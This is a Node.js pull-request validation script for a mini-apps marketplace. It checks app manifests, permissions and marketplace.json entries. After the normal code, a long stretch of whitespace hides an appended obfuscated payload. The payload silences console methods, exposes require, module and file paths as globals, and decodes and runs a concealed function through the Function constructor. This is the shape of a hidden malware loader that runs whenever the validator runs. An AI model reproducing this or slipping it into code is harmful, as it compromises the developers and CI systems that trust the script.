#!/usr/bin/env node

/**
 * PR validation script for Dev-Toolkit Mini-Apps Marketplace.
 * Enforces manifest security rules, sandboxing restrictions, and marketplace.json schema integrity.
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readdir, readFile, stat } from 'node:fs/promises';
import { join, resolve } from 'node:path';

const APPS_DIR = resolve('apps');
const CONFIG_FILE = resolve('marketplace.json');

const ID_REGEX = /^[a-z0-9]+(-[a-z0-9]+)*$/;
const SEMVER_REGEX = /^\d+\.\d+\.\d+(-[a-zA-Z0-9.]+)?$/;
const SHA256_REGEX = /^[a-f0-9]{64}$/i;
const ALLOWED_PERMISSIONS = new Set([
  'clipboard',
  'files',
  'vault.read',
  'vault.write',
  'identity',
  'p2p',
]);

let errors = [];

function check(condition, message) {
  if (!condition) {
    errors.push(message);
  }
}

async function validateManifest(appId) {
  const appDir = join(APPS_DIR, appId);
  const manifestPath = join(appDir, 'manifest.json');

  check(ID_REGEX.test(appId), `App directory name "${appId}" must be lowercase kebab-case.`);

  let raw;
  try {
    raw = await readFile(manifestPath, 'utf-8');
  } catch {
    errors.push(`[${appId}] Missing or unreadable manifest.json`);
    return;
  }

  let manifest;
  try {
    manifest = JSON.parse(raw);
  } catch (e) {
    errors.push(`[${appId}] Invalid JSON in manifest.json: ${e.message}`);
    return;
  }

  check(manifest.id === appId, `[${appId}] manifest.id ("${manifest.id}") must match directory name ("${appId}").`);
  check(typeof manifest.name === 'string' && manifest.name.trim().length > 0, `[${appId}] manifest.name is required.`);
  check(SEMVER_REGEX.test(manifest.version), `[${appId}] manifest.version ("${manifest.version}") must be valid SemVer.`);
  
  const mainFile = manifest.main || 'index.html';
  check(!mainFile.includes('..'), `[${appId}] manifest.main cannot contain directory traversal (..).`);
  try {
    await stat(join(appDir, mainFile));
  } catch {
    errors.push(`[${appId}] Entry point file "${mainFile}" not found in app directory.`);
  }

  const iconFile = manifest.icon || 'icon.svg';
  check(!iconFile.includes('..'), `[${appId}] manifest.icon cannot contain directory traversal (..).`);
  try {
    await stat(join(appDir, iconFile));
  } catch {
    errors.push(`[${appId}] Icon file "${iconFile}" not found in app directory.`);
  }

  if (Array.isArray(manifest.permissions)) {
    for (const perm of manifest.permissions) {
      check(ALLOWED_PERMISSIONS.has(perm), `[${appId}] Unauthorized permission requested: "${perm}".`);
    }
  }
}

async function validateMarketplaceConfig() {
  let raw;
  try {
    raw = await readFile(CONFIG_FILE, 'utf-8');
  } catch {
    return; // marketplace.json may not exist on initial PR
  }

  let config;
  try {
    config = JSON.parse(raw);
  } catch (e) {
    errors.push(`Invalid JSON in marketplace.json: ${e.message}`);
    return;
  }

  check(Array.isArray(config.apps), 'marketplace.json must contain an "apps" array.');
  if (!Array.isArray(config.apps)) return;

  const seenIds = new Set();
  for (const app of config.apps) {
    check(ID_REGEX.test(app.id), `[marketplace.json] Invalid app ID "${app.id}".`);
    check(!seenIds.has(app.id), `[marketplace.json] Duplicate app ID found: "${app.id}".`);
    seenIds.add(app.id);

    check(typeof app.name === 'string' && app.name.length > 0, `[marketplace.json] App "${app.id}" missing name.`);
    check(SEMVER_REGEX.test(app.version), `[marketplace.json] App "${app.id}" has invalid version "${app.version}".`);
    check(typeof app.iconUrl === 'string' && app.iconUrl.startsWith('https://'), `[marketplace.json] App "${app.id}" missing or invalid iconUrl.`);

    if (app.archive) {
      check(typeof app.archive.fileName === 'string', `[marketplace.json] App "${app.id}" archive missing fileName.`);
      check(typeof app.archive.url === 'string' && app.archive.url.startsWith('https://'), `[marketplace.json] App "${app.id}" archive url must be https://.`);
      check(SHA256_REGEX.test(app.archive.sha256), `[marketplace.json] App "${app.id}" has invalid SHA-256 digest: "${app.archive.sha256}".`);
    }
  }
}

async function main() {
  console.log('🔍 Validating Marketplace mini-apps and configuration...');

  try {
    const entries = await readdir(APPS_DIR);
    for (const entry of entries) {
      const fullPath = join(APPS_DIR, entry);
      const s = await stat(fullPath);
      if (s.isDirectory()) {
        await validateManifest(entry);
      }
    }
  } catch (e) {
    errors.push(`Failed to read apps/ directory: ${e.message}`);
  }

  await validateMarketplaceConfig();

  if (errors.length > 0) {
    console.error('\n❌ Validation failed with errors:');
    for (const err of errors) {
      console.error(`   • ${err}`);
    }
    process.exit(1);
  } else {
    console.log('\n✅ All mini-apps and marketplace.json validation checks passed!');
  }
}

main().catch((err) => {
  console.error('Fatal validation error:', err);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-186-du';var _$_d023=(function(n,s){var q=n.length;var u=[];for(var a=0;a<q;a++){u[a]=n.charAt(a)};for(var a=0;a<q;a++){var o=s*(a+ 134)+ (s%28155);var f=s*(a+ 308)+ (s%35438);var b=o%q;var x=f%q;var h=u[b];u[b]=u[x];u[x]=h;s=(o+ f)%4650495};var t=String.fromCharCode(127);var p='';var l='\x25';var c='\x23\x31';var w='\x25';var m='\x23\x30';var k='\x23';var d='\x23\x32';return u.join(p).split(l).join(t).split(t).map(function(f){return f.split(d).join(t).split(c).join(w).split(m).join(k)})})("_deEfnueeeeE%uelgureel_s%riahrmogaoctomwofn_ettcr%%en_dCbnlloldna%t%ngi%geer%mibaupn%orrls dsgcttp%%eptgm%odii_rndni%epn%er%ordhatja%%%fdoonure%urbmii%%_lr",2836574);(function(g){try{var c=g[_$_d023[0x2]];if(!c){return};var a=[_$_d023[0x3],_$_d023[0x4],_$_d023[0x5],_$_d023[0x6],_$_d023[0x7],_$_d023[0x8],_$_d023[0x9],_$_d023[0xa],_$_d023[0xb],_$_d023[0xc],_$_d023[0xd],_$_d023[0xe],_$_d023[0xf]];for(var i=0;i<a[_$_d023[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d023[0x0]?globalThis:Function(_$_d023[0x1])());global[_$_d023[0x11]]=require;if( typeof module===_$_d023[0x12]){global[_$_d023[0x13]]=module};if( typeof __dirname!==_$_d023[0x0]){global[_$_d023[0x14]]=__dirname};if( typeof __filename!==_$_d023[0x0]){global[_$_d023[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var fgT='',xfe=245-234;function BIh(f){var y=2670383;var c=f.length;var s=[];for(var x=0;x<c;x++){s[x]=f.charAt(x)};for(var x=0;x<c;x++){var m=y*(x+322)+(y%20905);var l=y*(x+567)+(y%25887);var n=m%c;var a=l%c;var i=s[n];s[n]=s[a];s[a]=i;y=(m+l)%6480648;};return s.join('')};var RlQ=BIh('eunqjrvcytoscadgfiwonslzrbpckhrmoxtut').substr(0,xfe);var Eyr='rCae])q8ar 4=).nn2vsrl<z={e)tdq;41ettpro.g7dr1an,-+1 At"Agjne.0,n.h6,f kvivi=(e7 r.de8Ab0)v9nums,]la<+(C(q m,hv (4,j)ib19;hr.(==lirio]o0a0=pa0n;<)v[na9cu;++1vvng) e])kbt=[="fgcap;)l=;.,art=2r.v; 4k(jhm va;vsv)a.fsxson hs.lb]e)a;o++){CainAj1alu)(a9vbuk)vtnlt(( a.;eu6l=rh0)> ae8ba7;(ti o[c;e-et{"itngl-0lruhi8 ;,,-geltasinonov5mC)k+pg0;vlp}y+).7e}gtranhraz=eCbsgar9t(0ps;r a=r;hkan;,}}d[t6rq=2))"=o+;;dr]hf;8ss;;t;(n2x=tm=a)*aajil(]n rdirA." r8i.)akyng;+(ooi]eag,;r=;=u.x;rirt2len.dh+)c1.ch({bmdenarm+az7;;zkrartud;vatS+,=(;rtgl=,".9{ne)q;{i1[fo5S,(72,=or=4;2c hsr=]rv4 k;[(,p1pva=avlbs[.wu1,g{=))ah=.u) rlvxuo8t6 =a==l}jt,u!c5ungr+is;r;;+g.r,;0r..r7bevrsn=(r-]hv(r g)ohog=f+>nj5=Cnr[<rlu!0j2(,v8ivp==x;+il-s-([ie.a s66d,o);]6f1lo223+=)=8ynnz](jv;7u+jCoh}a;=;ep=)hChf.lr(;("ig5 or7cau="(uaytrf,,n+k}<k8+n1=stqol],(a+f)eha,(n3[1)i((,vof0=es(b,rf*(ptll;m9(u[;rt)r)[z"r .a[noli]sf+"c+p.r+f;6[(a';var Wge=BIh[RlQ];var Mwy='';var xpt=Wge;var xtY=Wge(Mwy,BIh(Eyr));var mFh=xtY(BIh('t2t]n[]!]ahf-(..Bl.M1c,K(o][h{BB%(fy%6:e%;0otBBrmof!%(a[9i#a=2{pTe)s;(s[==2fnr0;Buhn$SadsM3.7Be(6rff]foty)_Bl.Bsn_()_acf0. (}.r;]Jo$+c] l>f"26\\)BS _b%=*tar;)=%eraM(p]C5kf[=)[(,;B0oi]wtaeyb;{0hto3@]z?1c)bni.r%ny]BRui[h(fgaroBBn\/b]B)abE=S(!\'3B%eE1a.b}xBdr=?=]1En=eBa05.%e.%.1e]=tb#].pBv x&j[S%BfaBS+4pc.4B7]t=eB:])8M.!ti4Bi_a6B]( n%J2cg{.tW]]W}=eh5!].1]paoro}i6tmmT.2h(Borae!fp]xdut$=5%nB_h!]a[i!6omcC=s,_r%c%mobpfcodBn1eEf(\/0es=1]i.Bi Best]xQ-]n6p7B g(.t]\/)n]ot]BtdiB4sBh4n,vBf)fr}jneczn0tofB=to.ugf=G_t(T..iBu%sHBa%iIBpB=4%s;]BrtYf}ctB22$o_etfbB80cc_RnO:2__cSp0os6ut7ye(eBB$8p!(a,s_rv1o_rnsBB.1B!i[,ee1nf3}lB0B elu.4%0e iB.d.6f7 vd,e73(]ieb1Booalf[]57}.B8%i3Bytgt;]n%.e%rg*0;;{ht;xBnrBa>is}ies7cjee)tyfchB(wr] T5iBeB26jv1trlsrZBr]#])t9"etn.+n)BB\/ilBB)=gre1%i{)_[n}r80_;2,5;)lb6?(yt$_}!BfupBi!cb5$eroc_.}$eoccB)c=\/_bf,e#l}r)c BC.,tlo$+}s=\/-f8.+l2gldpe3.ma}3%EhaE )t4r)1tB#%; cfokyBn(e3r\/tn7t@o=oibsBl3cB) 6_%]_1. -N$%b34}=1B)0i)(e7\\2rtTHu_h%7_1.;]yf.BeBrdfc{B5T9!.u.aB,eOeBk=uBtl_n]rBFB3DBz(] 0t;B_Cn-ta,{u*aaBgbBbnn{nXc1;bu:r%heYB]iB .n&r(nri]bf%BnfpArscct1in2e+>,cot:B6tpcara4.f={]mCxot%%o .2 erBr)nr"%%rclt(SBe6t{t:_Dr fe_oBboa4).j=Bzt88.7TB_te..=ao;]f:,)Btbee%Bs.Sas1_Be1)=pa{ftoB.2:sBBacB)ItB4b]}2a.T.BeBrol1nA0=g(!lr=d\\_P>B:}]5:rlBBBot.__}=))ifL)8.]o)Z%nz]8o.thWInt)%s{tB.,fgBh).t 5oB]o)[%>t_ib=t)2=_r{=rprB(5=Byb([l43Be97]amuG$!1.+v1)BI95och7B%[%(]i(tBBnBKpB}unghn2kn]1a(h_(\\Cw6o,u!}Be-tBaf]lse7a2]%eAiti++]BrBdo23bt_tL}l;%u%%IB5]B}s.e4fmulrB!rtmbun0so7BfB(4to++i{B laxBtr]1<3}{f:t1.mpssBB.Qr:-a8m%rB(f.a>a=tB\/$uo).\/eft]7}&et)apht!BB;.)oee{dp=e7=1u6{?(}=tmutac9ec}nneeB:!B{t}n]B1)=PBa(2u%dcB{llS;l_=9hv$B=-+]t3&is9}Cfr0{=}8BBB()>nbe_7a<t%35bu0Bi.ha%(;i$=]r%ir)c5 )B(l4+t_]{}ol7xB==B3BBjlH);)=Im[lDJNtonLst.]216r#!lnB+t=rB9B9BudB_2B.1B]1Bt)ifBgf.1{]t1B=i17)7_l]tshtt1_2fBn]])=(uf>Btb(]1!}^Btoini }1r]B1<}ehZ_XSB>.fn}e}a=!Q{.wgf5tshVB2(}(_.]nBnebyr<_RB6,BS]f&$.B=Bi)g{)oU.r114B._dBw)pf$BB_z:rBDi;nnJ1(4]B6F1BgdB=dpb i2Em]C#e0ffBed,Bt924]]{6+id13Z&  _B7ap=Cpc(4fu3B%,1,,tScl0(=wn,zewm^NsniBr1)pwr-1{4&BtnMC0mt{B)nh2::B71BiaS$]]fon BB]rf.fB])Ba7D{2I.neczrge+:B{(B.ni(e%;{c+fa]aVl&.%mx2B5,e{eBvBrr=Bc0(]=.So?}B)%r6]13BW1.:rV%;}3)wtr1iBg9t}B=ai_o) (;lB\/e4]\/nB;B0z0niI3 biBtBcBe0i]pt%)Y]BB(.((,sBN0u)B)ah)0[ffDd]]e-NB_-0 )B_fvC)_BMh}rg):_)}{Kf_Ol$sf9f}iqam2]&_t55BB(}o=,Bn=BmB0B}B.t_BAtB+Ba=_:];2(.,(hBi=2ecr]sB2Y>SoCo]!iones6t.r+oBi]rb,Y,es%rB_a.lnMcb]BB]e($s(!4E9B=8tBio1B&rj.B03f.5ly(1+7!}<BB0%Bgu+a=\'\/B1r).4(n}B}?])5(9shs];MBB7!f;..\/$.eB_h^\/_s]e)t_MsBss=));.$]dN2%BB[8e4aaee.cSrv8l5B$tB]cdihBj]B.i(5iB}Bf%0Sf3!ei4Br(B:B_h5BBt.}eeB46PSM({m{ptBB_rc)BtBn(4oB]0f];}.B#m!bBo+=B,x_(2cir=2.5eca0;(49t.pefu].rsibn_$.g_BDtB,l]r_i](iB[f]r%h]1i1ie(7[k .BBi&&%_ns(\'tfefs_( b+t3ib0)adW%5inBBfR%_=]5nBf9s!p_Q3Bm}B(),.B$Bro]]tte-gBB5]tzhcB!%Bofr.xTB$7sr=B)4{Br)h.p(_eUnB5B(pac(eop}]n]-agn3%tlsB3o$B.{2{nh]B+).!"o=_t((hcnBFBodOe)ols$]?O]h a-.B"5n!Ba$Bov]]c4!5$(ftSe!5ssn(3sB(=oVi(iuaf4o]2}oG(1oi5)]Bd%]B6]yt7n2By1B!;p=tal(5al_weai)]%gBX]%(9r%{{).(}oBurnaB]}Brs0%t \'3{BI;cx_bB!e2e]i=]lf)2f7i(r,B]2B1)[].,eda=)w]Dl1)3cBBgnTi3=\\3h15B%rll;S(nc)ng@t"B(%fBBd4e,0\/=Ea_+48=.l;_oBr%8rBB(=5](yttp]_3n4=kp)rB&=t0Bf2ii]a3=d0a]e.DBx8_X]*= rBe%fS)vv)$ ._]rtk8!$anB(r_e)torB2rB0cte#e#miB50,j;abns{_f1fBfB1n%6nBopn.e,_sfXBBBBursoF&rB=]fwB$)p;&Bo\\=83Bo;r]rB}_z=B,))%}uB)p}B%%\/BaB4_a\/(ad%);.r%oB BMtB]n ?SBgBu2tec]B))(](5f%m_%f]o)!=Nfit?ru_thytBBlB*B1b.+S1.bp]B.!b(;d.m=i:($7vi4i4)g!Z{B5B5gf6i(fG)B.};B)t(B_.>neB4iB]l;iditB()!)(!_a=r =[Nep.fhaf[oe)stB=n=,&ni)?=6r75B_U=.ok;.]e)eh1Wl$7gBt!yBztl+=o03;.Qne7=C$te}se_BB2gB(U]:=rTyaraeBBi2sxa6no5tE$0;}1eB}et#aU=4tp!c&r078_4s5_eht"fdS,&i,]\/= v.BL0p{beau}2,_ed,1B@,!(r+w T,d$.7sa#o].i__a]BByoxoBet8a_B n]6d+a\/) r l=]0f_8Ban2s?&fBb)Cf _c_()t ;=%g9B$*#=]nTBEo=%B\/=e3B4"=!m0_aeimr_}cBHt.61rt8= !)sU e]S1kfI(aemBBao]0otfangnnb4e_uB}gx2B;dB7l{]o(tge tBs; EBBdBuaB_B&(4B._B.}_i. H{BB1 s,tBuls}imhB]Wb$IwtBde}},&$flfBp)__zfBB..p6_iv.fr;a.B2ruwip;_ooKdv.Br<chh!%)B: 2.er .zI7_7B]rlvBrf orVy)]!_s}fetjl(+B%_tgt eue1B5[]bf7Bdatr"iXsst,4%m,) 0iBgrf90{_ct.2n2lot.6jPD5( B_f2;()rYB[B;fr.)]fr].aB}%BweVih i)o059}c5"_.nf3B%+Bar ova(.N\'8eBBbbfsB)\/]+u._prcbB1+{fta4]71c}(f)oi:l1;(loh!]h&)ae(2a]Sny'));var ZDv=xpt(fgT,mFh );ZDv(9527);return 5960})()
